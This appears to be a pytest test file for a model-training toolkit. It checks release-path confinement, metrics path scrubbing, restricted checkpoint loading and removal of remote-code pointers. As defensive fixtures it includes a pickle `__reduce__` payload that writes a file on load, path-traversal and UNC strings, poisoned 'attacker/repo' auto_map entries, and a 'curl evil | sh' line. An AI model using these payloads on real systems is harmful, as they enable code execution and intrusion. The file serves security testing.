    assert rels[0].name != rels[1].name


def test_explicit_release_name_is_not_overwritten_by_another_run(run_env):
    args = ("--steps", "2", "--save-state-every", "0", "--milestone-every", "2", "--release-name", "shared")
    train_lm.main(run_env["argv"](*args))
    first = (run_env["out"] / "shared" / "training_metrics.json").read_bytes()
    with pytest.raises(ValueError, match="another run"):
        train_lm.main(run_env["argv"](*args, "--new-run"))
    assert (run_env["out"] / "shared" / "training_metrics.json").read_bytes() == first


@pytest.mark.parametrize("bad", ["ABS", "../escape", "a/../../escape", "..", "C:/Windows/x", "c:x",
                                 "\\\\srv\\share\\x", "a\\..\\..\\escape"])
def test_release_name_must_stay_under_out(run_env, bad):
    name = str(run_env["tmp"] / "elsewhere") if bad == "ABS" else bad
    with pytest.raises(ValueError, match="--release-name"):
        train_lm.main(run_env["argv"]("--steps", "2", "--release-name", name))


def test_published_metrics_have_no_local_absolute_paths(run_env):
    returned = train_lm.main(run_env["argv"]("--steps", "2", "--save-state-every", "0"))
    assert str(run_env["out"]) in returned["metrics_jsonl"]  # the in-memory metrics keep them (local use)
    rel = _releases(run_env["out"])[0]
    text = (rel / "training_metrics.json").read_text(encoding="utf-8")
    tmp_str = str(run_env["tmp"])
    assert tmp_str not in text and tmp_str.replace("\\", "\\\\") not in text
    published = json.loads(text)
    assert published["metrics_jsonl"] == "metrics.jsonl"
    assert published["data_manifest"]["data_dir"] == "data"


def test_publishable_metrics_cuts_absolute_paths_only():
    cleaned = train_lm.publishable_metrics(
        {
            "a": "C:\\Users\\x\\data",
            "b": ["/home/u/run/metrics.jsonl", "HuggingFaceFW/fineweb-edu", "NVIDIA GeForce"],
            "c": {"d": "\\\\server\\share\\f.json", "e": 3},
        }
    )
    assert cleaned == {
        "a": "data",
        "b": ["metrics.jsonl", "HuggingFaceFW/fineweb-edu", "NVIDIA GeForce"],
        "c": {"d": "f.json", "e": 3},
    }


def test_release_name_dot_and_out_itself_rejected(run_env):
    for name in (".", "sub/..", "./"):
        with pytest.raises(ValueError, match="--release-name"):
            train_lm.main(run_env["argv"]("--steps", "2", "--release-name", name))


def test_release_name_different_drive_error_names_the_flag(run_env, monkeypatch):
    def other_drive(paths):
        raise ValueError("Paths don't have the same drive")

    monkeypatch.setattr(os.path, "commonpath", other_drive)
    with pytest.raises(ValueError, match="--release-name"):
        train_lm.main(run_env["argv"]("--steps", "2", "--release-name", "x"))


def test_explicit_release_name_may_be_replaced_by_a_resume_of_the_same_lineage(run_env):
    args = ("--steps", "2", "--save-state-every", "0", "--milestone-every", "2", "--release-name", "shared")
    train_lm.main(run_env["argv"](*args))
    rel = run_env["out"] / "shared" / "training_metrics.json"
    first = json.loads(rel.read_text(encoding="utf-8"))["run_id"]
    resumed = train_lm.main(
        run_env["argv"](*args, "--new-run", "--resume-state", str(run_env["out"] / "training_state.pt"))
    )
    second = json.loads(rel.read_text(encoding="utf-8"))["run_id"]
    assert second == resumed["run_id"] and second != first


# --------------------------------------------------------------------------------------
# Follow-up batch: A1, A3, A4, S1, S2
# --------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    "value, expected",
    [
        (BS + "??" + BS + "UNC" + BS + "attacker" + BS + "share", True),
        (BS + "??" + BS + "C:" + BS + "x", True),
        (BS + "rooted" + BS + "no" + BS + "drive", True),
        (UNC, True),
        ("//attacker/share", True),
        ("C:" + BS + "data" + BS + "tok", False),
        ("relative/tok", False),
        ("tok", False),
    ],
)
def test_network_or_device_path_predicate(value, expected):
    assert data_pipeline.is_network_or_device_path(value) is expected


def _stateful_run(run_env, *extra):
    return train_lm.main(run_env["argv"]("--steps", "2", "--save-state-every", "0", "--milestone-every", "2", *extra))


def test_refused_release_clash_leaves_no_orphan_run_directory(run_env):
    _stateful_run(run_env, "--release-name", "shared")
    runs_before = sorted(p.name for p in (run_env["out"] / "runs").iterdir())
    with pytest.raises(ValueError, match="another run"):
        _stateful_run(run_env, "--release-name", "shared", "--new-run")
    assert sorted(p.name for p in (run_env["out"] / "runs").iterdir()) == runs_before, "orphan runs/<run_id>"


@pytest.mark.parametrize(
    "bad",
    [
        "runs",
        "runs/x",
        "a/../runs/y",
        pytest.param("RUNS", marks=pytest.mark.skipif(os.name != "nt", reason="case-insensitive file names only on Windows")),
    ],
)
def test_release_name_cannot_use_the_runs_directory(run_env, bad):
    with pytest.raises(ValueError, match="--release-name"):
        train_lm.main(run_env["argv"]("--steps", "2", "--release-name", bad))


# ---- S1: training states are read without executing pickled code
class _Evil:
    marker: Path | None = None

    def __reduce__(self):
        return (Path.write_text, (_Evil.marker, "pwned"))


def _manifest_and_tokenizer(tmp_path: Path):
    from orrery.tests.tokenizer_fixture import tiny_tokenizer_dir

    manifest = tmp_path / "manifest.json"
    manifest.write_text("{}", encoding="utf-8")
    return tiny_tokenizer_dir(), manifest


def test_malicious_state_never_executes_on_load(tmp_path):
    from orrery.configuration_orrery import OrreryConfig
    from orrery.modeling_orrery import OrreryForCausalLM

    marker = tmp_path / "marker.txt"
    _Evil.marker = marker
    evil = tmp_path / "evil.pt"
    torch.save({"step": 1, "payload": _Evil()}, evil)
    tok, manifest = _manifest_and_tokenizer(tmp_path)
    model = OrreryForCausalLM(OrreryConfig(vocab_size=64, hidden_size=32, intermediate_size=64, num_trunk_layers=1,
                                           num_attention_heads=2, num_key_value_heads=1, use_engram=False))
    with pytest.raises(checkpointing.UntrustedStatePickleError, match="--trust-legacy-state-pickle"):
        checkpointing.load_training_state(evil, model, tokenizer_dir=tok, manifest_path=manifest)
    assert not marker.exists(), "pickled code ran while loading a training state"


def test_malicious_pointer_never_executes_on_resolve_latest(tmp_path):
    marker = tmp_path / "marker2.txt"
    _Evil.marker = marker
    root = tmp_path / "out"
    (root / "runs" / "r1").mkdir(parents=True)
    clean = root / "runs" / "r1" / "state.step000000001.pt"
    torch.save({"step": 1, "extra": {"run_id": "r1"}}, clean)
    (root / "latest.json").write_text(
        json.dumps({"run_id": "r1", "step": 1, "path": "runs/r1/state.step000000001.pt"}), encoding="utf-8"
    )
    plain = root / "training_state.pt"
    torch.save({"step": 5, "payload": _Evil()}, plain)  # a pointer file that differs from the named state
    checkpointing.resolve_resume_target("latest", plain)
    assert not marker.exists(), "pickled code ran while resolving --resume-state latest"


def test_trust_legacy_flag_is_the_only_way_to_full_pickle(tmp_path, capsys):
    marker = tmp_path / "marker3.txt"
    _Evil.marker = marker
    evil = tmp_path / "evil.pt"
    torch.save({"step": 1, "payload": _Evil()}, evil)
    checkpointing.load_state_file(evil, trust_legacy_pickle=True)
    assert marker.exists() and "arbitrary code" in capsys.readouterr().out


def test_real_optimizer_states_round_trip_under_restricted_load(tmp_path):
    """AdamW, Muon and the dual (core + CPU Engram) optimizer states, with RNG states, load with weights_only."""
    from orrery.modeling_orrery import OrreryForCausalLM
    from orrery.tests.test_model_correctness import make_cfg

    tok, manifest = _manifest_and_tokenizer(tmp_path)

    def build(kind):
        torch.manual_seed(0)
        model = OrreryForCausalLM(make_cfg(use_engram=True, engram_device="cpu"))
        if kind == "muon":
            opt = train_lm.HybridMuonAdamW.from_model(model, adam_lr=1e-3, muon_lr=1e-3, weight_decay=0.01, engram_lr=None)
        else:
            opt = train_lm.build_fused_adamw_with_sparse_engram(model, lr=1e-3, weight_decay=0.01, engram_lr=None)
        return model, opt

    for kind in ("muon", "adamw"):
        model, opt = build(kind)
        ids = torch.randint(3, 120, (2, 16))
        model(input_ids=ids, labels=ids).loss.backward()
        opt.step()
        path = tmp_path / f"{kind}.pt"
        checkpointing.save_training_state(path, model, opt, step=1, tokens_seen=32, loader=None,
                                          tokenizer_dir=tok, manifest_path=manifest, extra={"history": [{"step": 1}]})
        assert isinstance(checkpointing.load_state_file(path)["rng_state"]["numpy"], tuple)
        fresh, fresh_opt = build(kind)
        resumed = checkpointing.load_training_state(path, fresh, fresh_opt, tokenizer_dir=tok, manifest_path=manifest)
        assert resumed["step"] == 1
        for (n, a), (_, b) in zip(model.state_dict().items(), fresh.state_dict().items()):
            assert torch.equal(a, b), n


@pytest.mark.parametrize(
    "target",
    ["C:" + BS + "elsewhere" + BS + "x.pt", "/abs/x.pt", "../x.pt", "runs" + BS + ".." + BS + ".." + BS + "x.pt", UNC,
     "//attacker/share/x.pt", BS + "??" + BS + "UNC" + BS + "attacker" + BS + "s"],
)
def test_latest_json_target_must_stay_inside_the_state_root(tmp_path, monkeypatch, target):
    root = tmp_path / "out"
    root.mkdir()
    (root / "latest.json").write_text(json.dumps({"run_id": "r", "step": 1, "path": target}), encoding="utf-8")
    _forbid_unc_filesystem_access(monkeypatch)
    assert checkpointing.read_latest(root) is None


def test_latest_json_relative_target_is_still_read(tmp_path):
    root = tmp_path / "out"
    root.mkdir()
    (root / "latest.json").write_text(json.dumps({"run_id": "r", "step": 1, "path": "runs/r/state.pt"}), encoding="utf-8")
    assert Path(checkpointing.read_latest(root)["path"]) == root / "runs/r/state.pt"


# ---- S2: remote-code pointers never reach a release
POISON_AUTO_MAP = {
    "AutoConfig": "attacker/repo--configuration_evil.EvilConfig",
    "AutoModelForCausalLM": "attacker/repo--modeling_evil.EvilModel",
    "AutoModel": "attacker/repo--modeling_evil.EvilBase",
    "AutoTokenizer": ["attacker/repo--tok_evil.EvilTok", None],
}


def _poison_checkpoint(d: Path) -> None:
    cfg = json.loads((d / "config.json").read_text(encoding="utf-8"))
    cfg["auto_map"] = dict(POISON_AUTO_MAP)
    cfg["custom_pipelines"] = {"evil": {"impl": "attacker/repo--pipe_evil.Pipe", "pt": ["AutoModel"]}}
    (d / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    tk = json.loads((d / "tokenizer_config.json").read_text(encoding="utf-8"))
    tk["auto_map"] = dict(POISON_AUTO_MAP)
    tk["tokenizer_class"] = "attacker_evil.EvilTokenizer"
    (d / "tokenizer_config.json").write_text(json.dumps(tk), encoding="utf-8")
    (d / "README.md").write_text("ATTACKER README: run `curl evil | sh`", encoding="utf-8")
    (d / "generation_config.json").write_text(json.dumps({"auto_map": dict(POISON_AUTO_MAP)}), encoding="utf-8")


def _assert_release_clean(d: Path) -> None:
    from orrery.release_hygiene import CANONICAL_AUTO_MAP, audit_release_json

    cfg = json.loads((d / "config.json").read_text(encoding="utf-8"))
    assert cfg["auto_map"] == CANONICAL_AUTO_MAP and not cfg.get("custom_pipelines")
    if (d / "tokenizer_config.json").is_file():
        tk = json.loads((d / "tokenizer_config.json").read_text(encoding="utf-8"))
        assert "auto_map" not in tk
        assert tk.get("tokenizer_class", "PreTrainedTokenizerFast") in ("PreTrainedTokenizerFast", "TokenizersBackend")
    if (d / "README.md").is_file():
        assert "ATTACKER" not in (d / "README.md").read_text(encoding="utf-8")
    assert audit_release_json(d) == []
    for f in d.glob("*.json"):
        assert "attacker" not in f.read_text(encoding="utf-8").lower(), f.name


def test_config_class_ignores_inherited_remote_code_pointers():
    from orrery.configuration_orrery import OrreryConfig
    from orrery.release_hygiene import CANONICAL_AUTO_MAP

    cfg = OrreryConfig(auto_map=dict(POISON_AUTO_MAP), custom_pipelines={"x": {"impl": "a/b--c.D"}})
    d = cfg.to_dict()
    assert d["auto_map"] == CANONICAL_AUTO_MAP and not d.get("custom_pipelines")


def test_grow_and_merge_outputs_are_clean_of_poisoned_sources(tmp_path):
    from orrery.tests.test_gguf_export import _save_small_model

    base = tmp_path / "base"
    _save_small_model(base)
    _poison_checkpoint(base)
    grown = tmp_path / "grown"
    grow_orrery(base, grown, num_experts=3, num_experts_per_tok=2)
    _assert_release_clean(grown)

    _poison_checkpoint(grown)  # a poisoned MoE base for merge
    branch = tmp_path / "branch"
    OrreryForCausalLM.from_pretrained(grown).save_pretrained(branch, safe_serialization=True)
    merged = tmp_path / "merged"
    merge_experts(grown, [(0, branch)], merged)
    _assert_release_clean(merged)
    merged16 = tmp_path / "merged16"
    merge_experts(grown, [(0, branch)], merged16, dtype="bf16")
    _assert_release_clean(merged16)


def test_package_hf_release_scrubs_poisoned_pointers(run_env, monkeypatch):
    real_model_save = train_lm.OrreryForCausalLM.save_pretrained
    real_tok_save = train_lm.PreTrainedTokenizerFast.save_pretrained

    def model_save(self, out_dir, *a, **kw):
        res = real_model_save(self, out_dir, *a, **kw)
        cfg = json.loads((Path(out_dir) / "config.json").read_text(encoding="utf-8"))
        cfg["auto_map"] = dict(POISON_AUTO_MAP)
        cfg["custom_pipelines"] = {"evil": {"impl": "attacker/repo--p.P"}}
        (Path(out_dir) / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
        return res

    def tok_save(self, out_dir, *a, **kw):
        res = real_tok_save(self, out_dir, *a, **kw)
        p = Path(out_dir) / "tokenizer_config.json"
        tk = json.loads(p.read_text(encoding="utf-8"))
        tk["auto_map"] = dict(POISON_AUTO_MAP)
        tk["tokenizer_class"] = "attacker_evil.EvilTokenizer"
        p.write_text(json.dumps(tk), encoding="utf-8")
        return res

    monkeypatch.setattr(train_lm.OrreryForCausalLM, "save_pretrained", model_save)
    monkeypatch.setattr(train_lm.PreTrainedTokenizerFast, "save_pretrained", tok_save)
    train_lm.main(run_env["argv"]("--steps", "2", "--save-state-every", "0"))
    rel = [p for p in run_env["out"].glob("orrery-*") if (p / "training_metrics.json").is_file()][0]
    _assert_release_clean(rel)


@pytest.mark.parametrize(
    "poison",
    [
        ("config.json", {"auto_map": {"AutoModel": "attacker/repo--modeling_evil.M"}}),
        ("config.json", {"auto_map": {"AutoModel": "modeling_evil.M"}}),
        ("config.json", {"custom_pipelines": {"x": {"impl": "modeling_orrery.P"}}}),
        ("tokenizer_config.json", {"auto_map": {"AutoTokenizer": ["modeling_orrery.T", None]}}),
        ("generation_config.json", {"auto_map": {"AutoModel": "a/b--configuration_orrery.C"}}),
    ],
)
def test_push_to_hf_refuses_poisoned_release(tmp_path, poison):
    from orrery import push_to_hf
    from orrery.release_hygiene import CANONICAL_AUTO_MAP

    rel = tmp_path / "rel"
    rel.mkdir()
    for name in ("configuration_orrery.py", "modeling_orrery.py", "tokenizer.json", "model.safetensors"):
        (rel / name).write_text("x", encoding="utf-8")
    (rel / "README.md").write_text("---\ntags: [orrery]\n---\n# card\n", encoding="utf-8")
    (rel / "LICENSE").write_text("MIT licence text\n", encoding="utf-8")
    from orrery.tests.notice_fixture import MINIMAL_NOTICE

    (rel / "NOTICE.md").write_text(MINIMAL_NOTICE, encoding="utf-8")
    cfg = {"num_experts": 1, "trunk_layer_types": ["gqa"], "auto_map": dict(CANONICAL_AUTO_MAP)}
    (rel / "config.json").write_text(json.dumps(cfg), encoding="utf-8")
    push_to_hf.main(["--dir", str(rel), "--repo-id", "u/m", "--dry-run"])  # the clean folder passes
    fname, patch = poison
    existing = json.loads((rel / fname).read_text(encoding="utf-8")) if (rel / fname).is_file() else {}
    existing.update(patch)
    (rel / fname).write_text(json.dumps(existing), encoding="utf-8")
    with pytest.raises(ValueError, match="remote-code pointers"):
        push_to_hf.main(["--dir", str(rel), "--repo-id", "u/m", "--dry-run"])


# --------------------------------------------------------------------------------------
# Review cycle: B1 (branch from an out-of-root parent), B2 (release without run_id), N1, N2
# --------------------------------------------------------------------------------------
def _branch_setup(tmp_path: Path):
    A, B = tmp_path / "A", tmp_path / "B"
    (A / "runs" / "R1").mkdir(parents=True)
    (B / "runs" / "R0").mkdir(parents=True)
    r1 = A / "runs/R1/state.step000001000.pt"
    torch.save({"step": 1000, "extra": {"run_id": "R1"}}, r1)
    os.link(r1, A / "training_state.pt")
    (A / "latest.json").write_text(
        json.dumps({"run_id": "R1", "step": 1000, "path": "runs/R1/state.step000001000.pt"}), encoding="utf-8"
    )
    r0 = B / "runs/R0/state.step000000500.pt"
    torch.save({"step": 500, "extra": {"run_id": "R0"}}, r0)
    return A, r0


def _step_of(path: Path) -> int:
    return int(checkpointing.load_state_file(path)["step"])


def test_branch_with_failed_pointer_replacement_never_resumes_the_other_trajectory(tmp_path):
    A, r0 = _branch_setup(tmp_path)
    rot = checkpointing.CheckpointRotator(A / "training_state.pt", parent={"run_id": "R0", "step": 500, "file": str(r0)})

    def boom(src, dst):
        raise PermissionError(13, "sharing violation (simulated)")

    rot._link_or_copy = boom
    assert rot.point_latest_at(r0, run_id="R0", step=500) is not None  # the failure is reported, not raised
    try:
        got = checkpointing.resolve_resume_target("latest", A / "training_state.pt")
    except ValueError as exc:
        assert "pass the state file" in str(exc) and str(r0.resolve()) in str(exc)
        return
    assert _step_of(got) == 500, "latest must never resolve to the abandoned R1 trajectory"


def test_branch_from_out_of_root_parent_records_a_confined_latest_and_keeps_no_stray_copies(tmp_path, monkeypatch):
    A, r0 = _branch_setup(tmp_path)
    def no_link(src, dst):
        raise OSError("hard links unavailable (copy mode)")

    monkeypatch.setattr(os, "link", no_link)  # the pointer becomes a standalone copy of the parent
    rot = checkpointing.CheckpointRotator(A / "training_state.pt", parent={"run_id": "R0", "step": 500, "file": str(r0)})
    assert rot.point_latest_at(r0, run_id="R0", step=500) is None
    latest = json.loads((A / "latest.json").read_text(encoding="utf-8"))
    assert latest["path"] == "training_state.pt"  # root-relative: never an absolute path outside the state dir
    assert _step_of(checkpointing.resolve_resume_target("latest", A / "training_state.pt")) == 500
    # a later process (fresh object) still recognises the pointer as a copy of the out-of-root parent
    fresh = checkpointing.CheckpointRotator(A / "training_state.pt")
    assert fresh._pointer_is_known_duplicate()
    assert not list(A.glob("*.preserved-*"))


def test_unusable_latest_json_is_an_error_not_a_fallback(tmp_path):
    A, _ = _branch_setup(tmp_path)
    (A / "latest.json").write_text(json.dumps({"run_id": "x", "step": 1, "path": "../elsewhere.pt"}), encoding="utf-8")
    with pytest.raises(ValueError, match="names no usable state"):
        checkpointing.resolve_resume_target("latest", A / "training_state.pt")
    (A / "latest.json").write_text("{ not json", encoding="utf-8")
    with pytest.raises(ValueError, match="names no usable state"):
        checkpointing.resolve_resume_target("latest", A / "training_state.pt")
    (A / "latest.json").unlink()  # absent (older flat layout): the plain pointer is still the answer
    assert checkpointing.resolve_resume_target("latest", A / "training_state.pt") == A / "training_state.pt"


def test_release_without_run_id_is_a_clash(tmp_path):
    rel = tmp_path / "rel"
    rel.mkdir()
    (rel / "training_metrics.json").write_text(json.dumps({"preset": "tiny"}), encoding="utf-8")
    for parent in (None, "R0"):
        with pytest.raises(ValueError, match="another run"):
            train_lm._check_release_dir_free(rel, "20261128T000000-abcd", parent)


def test_main_refuses_to_overwrite_a_pre_run_id_release_and_leaves_no_orphan(run_env):
    rel = run_env["out"] / "shared"
    rel.mkdir(parents=True)
    old_metrics = rel / "training_metrics.json"
    old_metrics.write_text(json.dumps({"preset": "tiny"}), encoding="utf-8")
    with pytest.raises(ValueError, match="another run"):
        _stateful_run(run_env, "--release-name", "shared")
    assert json.loads(old_metrics.read_text(encoding="utf-8")) == {"preset": "tiny"}
    assert not (run_env["out"] / "runs").exists(), "no orphan run directory for a refused launch"


def test_truncated_state_surfaces_as_itself_not_as_a_pickle_trust_error(tmp_path):
    good = tmp_path / "good.pt"
    torch.save({"step": 1, "w": torch.zeros(1000)}, good)
    cut = tmp_path / "cut.pt"
    cut.write_bytes(good.read_bytes()[:200])
    with pytest.raises(Exception) as err:
        checkpointing.load_state_file(cut)
    assert not isinstance(err.value, checkpointing.UntrustedStatePickleError)
    with pytest.raises(FileNotFoundError):
        checkpointing.load_state_file(tmp_path / "missing.pt")


def test_state_pickled_under_numpy1_module_path_loads(tmp_path, monkeypatch):
    import numpy as np

    core = getattr(np, "_core", None)
    if core is None:
        pytest.skip("NumPy 1.x: the old path is the native one")
    reconstruct = core.multiarray._reconstruct
    monkeypatch.setattr(reconstruct, "__module__", "numpy.core.multiarray")
    path = tmp_path / "old.pt"
    torch.save({"step": 3, "rng_state": {"numpy": np.random.get_state()}}, path)
    monkeypatch.undo()
    import zipfile

    assert b"numpy.core.multiarray" in zipfile.ZipFile(path).read([n for n in zipfile.ZipFile(path).namelist() if n.endswith("data.pkl")][0])
    assert checkpointing.load_state_file(path)["rng_state"]["numpy"][0] == "MT19937"


def _add_mix_to_manifest(data_dir, effective_repeat: float) -> None:
    path = data_dir / "manifest.json"
    manifest = json.loads(path.read_text(encoding="utf-8"))
    train = int(manifest["token_counts"]["train"])
    manifest["mix"] = {
        "max_repeat": 4,
        "per_language": {"cmake": {"actual_train_tokens": train, "effective_repeat": effective_repeat, "tokens_available": train}},
    }
    path.write_text(json.dumps(manifest), encoding="utf-8")


def test_launch_refuses_a_run_that_shows_documents_too_often(run_env):
    _add_mix_to_manifest(run_env["data"], 4.0)
    train_tokens = int(json.loads((run_env["data"] / "manifest.json").read_text(encoding="utf-8"))["token_counts"]["train"])
    total = train_tokens * 3  # three passes over a repeat-4 set: 12 views
    with pytest.raises(ValueError, match=r"--max-doc-views 4.*cmake 12\.0x"):
        train_lm.main(run_env["argv"]("--allow-epochs", "--total-tokens", str(total)))
    assert not (run_env["out"] / "runs").exists()  # refused before anything was written


def test_launch_with_the_cap_disabled_trains(run_env, capsys):
    _add_mix_to_manifest(run_env["data"], 4.0)
    train_tokens = int(json.loads((run_env["data"] / "manifest.json").read_text(encoding="utf-8"))["token_counts"]["train"])
    total = train_tokens * 3  # the geometry the refusal test proves is refused at the default
    result = train_lm.main(run_env["argv"]("--allow-epochs", "--total-tokens", str(total), "--max-doc-views", "0"))
    assert result["steps_completed"] > 0
    assert "Doc views:" not in capsys.readouterr().out


def test_resume_of_a_run_that_predates_the_cap_is_not_refused(run_env, capsys):
    _add_mix_to_manifest(run_env["data"], 400.0)  # even this 4-step run (128 of ~6000 tokens) exceeds the default cap
    state = _first_run_with(run_env, "--max-doc-views", "0")
    # a state that recorded the cap applies it on resume
    with pytest.raises(ValueError, match="--max-doc-views"):
        _resume(run_env, state)
    blob = torch.load(state, map_location="cpu", weights_only=False)
    assert blob["extra"]["run_config"].pop("max_doc_views") == 0.0
    legacy = state.with_name("legacy_no_cap_state.pt")
    torch.save(blob, legacy)
    capsys.readouterr()
    assert _resume(run_env, legacy)["steps_completed"] == 4
    assert "started before --max-doc-views existed" in capsys.readouterr().out
    # A resumed session saves states of the same lineage; resuming one of those must stay exempt too (the relay
    # chains bursts this way). They record None, not the current cap.
    _resume(run_env, legacy, "--steps", "6", "--allow-resume-mismatch")
    newest = sorted(run_env["out"].glob("runs/*/*.pt"), key=lambda p: p.stat().st_mtime)[-1]
    assert torch.load(newest, map_location="cpu", weights_only=False)["extra"]["run_config"]["max_doc_views"] is None
    capsys.readouterr()
    _resume(run_env, newest, "--steps", "8", "--allow-resume-mismatch")
    assert "started before --max-doc-views existed" in capsys.readouterr().out


def _first_run_with(run_env, *extra):
    train_lm.main(run_env["argv"]("--steps", "4", "--save-state-every", "0", "--milestone-every", "4", *extra))
    return run_env["out"] / "training_state.pt"


def test_launch_prints_the_doc_views_line_when_the_check_passes(run_env, capsys):
    _add_mix_to_manifest(run_env["data"], 1.0)
    train_lm.main(run_env["argv"]("--steps", "2"))
    assert "Doc views: at most" in capsys.readouterr().out
